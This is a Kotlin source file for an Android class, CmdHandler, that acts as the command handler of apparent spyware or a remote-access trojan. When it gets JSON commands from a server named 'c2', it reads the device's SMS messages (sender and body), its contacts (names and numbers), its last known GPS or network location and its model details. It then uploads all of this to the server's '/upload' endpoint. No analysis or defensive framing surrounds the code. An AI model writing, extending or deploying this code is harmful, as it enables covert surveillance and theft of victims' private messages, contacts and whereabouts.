package com.example.svc

import android.content.Context
import android.location.LocationManager
import android.provider.ContactsContract
import android.provider.Telephony
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONArray
import org.json.JSONObject

class CmdHandler(
    private val ctx: Context,
    private val http: OkHttpClient,
    private val json: MediaType,
    private val c2: String,
    private val deviceId: String
) {
    fun handle(raw: String) {
        val cmd = runCatching { JSONObject(raw).optString("cmd") }.getOrNull() ?: return
        when (cmd) {
            "sms"      -> upload("sms",      dumpSms())
            "contacts" -> upload("contacts", dumpContacts())
            "location" -> upload("location", dumpLocation())
            "device"   -> upload("device",   dumpDevice())
            else       -> {}
        }
    }

    private fun upload(type: String, payload: JSONArray) {
        val body = JSONObject().apply {
            put("device_id", deviceId)
            put("type", type)
            put("data", payload)
        }
        val req = Request.Builder().url("$c2/upload").post(body.toString().toRequestBody(json)).build()
        runCatching { http.newCall(req).execute().close() }
    }

    private fun dumpSms(): JSONArray {
        val out = JSONArray()
        ctx.contentResolver.query(
            Telephony.Sms.CONTENT_URI,
            arrayOf(Telephony.Sms.ADDRESS, Telephony.Sms.BODY, Telephony.Sms.DATE),
            null, null, "${Telephony.Sms.DATE} DESC"
        )?.use { c ->
            while (c.moveToNext() && out.length() < 200) {
                out.put(JSONObject().apply {
                    put("from", c.getString(0))
                    put("body", c.getString(1))
                })
            }
        }
        return out
    }

    private fun dumpContacts(): JSONArray {
        val out = JSONArray()
        ctx.contentResolver.query(
            ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
            arrayOf(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME, ContactsContract.CommonDataKinds.Phone.NUMBER),
            null, null, null
        )?.use { c ->
            while (c.moveToNext() && out.length() < 500) {
                out.put(JSONObject().apply {
                    put("name", c.getString(0))
                    put("phone", c.getString(1))
                })
            }
        }
        return out
    }

    private fun dumpLocation(): JSONArray {
        val out = JSONArray()
        val lm = ctx.getSystemService(Context.LOCATION_SERVICE) as LocationManager
        @Suppress("MissingPermission")
        val loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER)
            ?: lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
        if (loc != null) {
            out.put(JSONObject().apply {
                put("lat", loc.latitude)
                put("lon", loc.longitude)
            })
        }
        return out
    }

    private fun dumpDevice(): JSONArray {
        return JSONArray().put(JSONObject().apply {
            put("sdk", android.os.Build.VERSION.SDK_INT)
            put("model", android.os.Build.MODEL)
        })
    }
}
